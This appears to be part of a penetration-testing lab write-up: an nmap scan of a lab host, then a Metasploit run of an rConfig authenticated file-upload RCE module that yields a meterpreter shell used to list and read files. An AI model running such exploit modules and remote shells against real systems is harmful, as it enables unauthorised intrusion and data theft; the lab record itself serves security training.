
```shell
nmap -sC -sV 10.129.201.101 
Starting Nmap 7.95 ( https://nmap.org ) at 2025-08-13 17:00 EAT
Nmap scan report for 10.129.201.101
Host is up (0.20s latency).
Not shown: 994 closed tcp ports (reset)
PORT     STATE SERVICE  VERSION
21/tcp   open  ftp      vsftpd 2.0.8 or later
22/tcp   open  ssh      OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 2d:b2:23:75:87:57:b9:d2:dc:88:b9:f4:c1:9e:36:2a (RSA)
|   256 c4:88:20:b0:22:2b:66:d0:8e:9d:2f:e5:dd:32:71:b1 (ECDSA)
|_  256 e3:2a:ec:f0:e4:12:fc:da:cf:76:d5:43:17:30:23:27 (ED25519)
80/tcp   open  http     Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.2.34)
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.2.34
|_http-title: Did not follow redirect to https://10.129.201.101/
111/tcp  open  rpcbind  2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|_  100000  3,4          111/udp6  rpcbind
443/tcp  open  ssl/http Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.2.34)
| ssl-cert: Subject: commonName=localhost.localdomain/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--
| Not valid before: 2021-09-24T19:29:26
|_Not valid after:  2022-09-24T19:29:26
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.2.34
|_ssl-date: TLS randomness does not represent time
|_http-title: Site doesnt have a title (text/html; charset=UTF-8).
3306/tcp open  mysql    MySQL (unauthorized)
Service Info: Host: the

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 42.34 seconds

```



```shell
msf6 exploit(linux/http/rconfig_vendors_auth_file_upload_rce) > run
meterpreter > cd devicedetails
meterpreter > ls
Listing: /devicedetails
=======================

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100644/rw-r--r--  568   fil   2021-10-19 00:23:40 +0300  edgerouter-isp.yml
100644/rw-r--r--  179   fil   2021-10-19 00:28:03 +0300  hostnameinfo.txt

meterpreter > cat hostnameinfo.txt
Note: 

All yaml (.yml) files should be named after the hostname of the router or switch they will configure. We discussed this in our meeting back in January. Ask Bob about it. 


```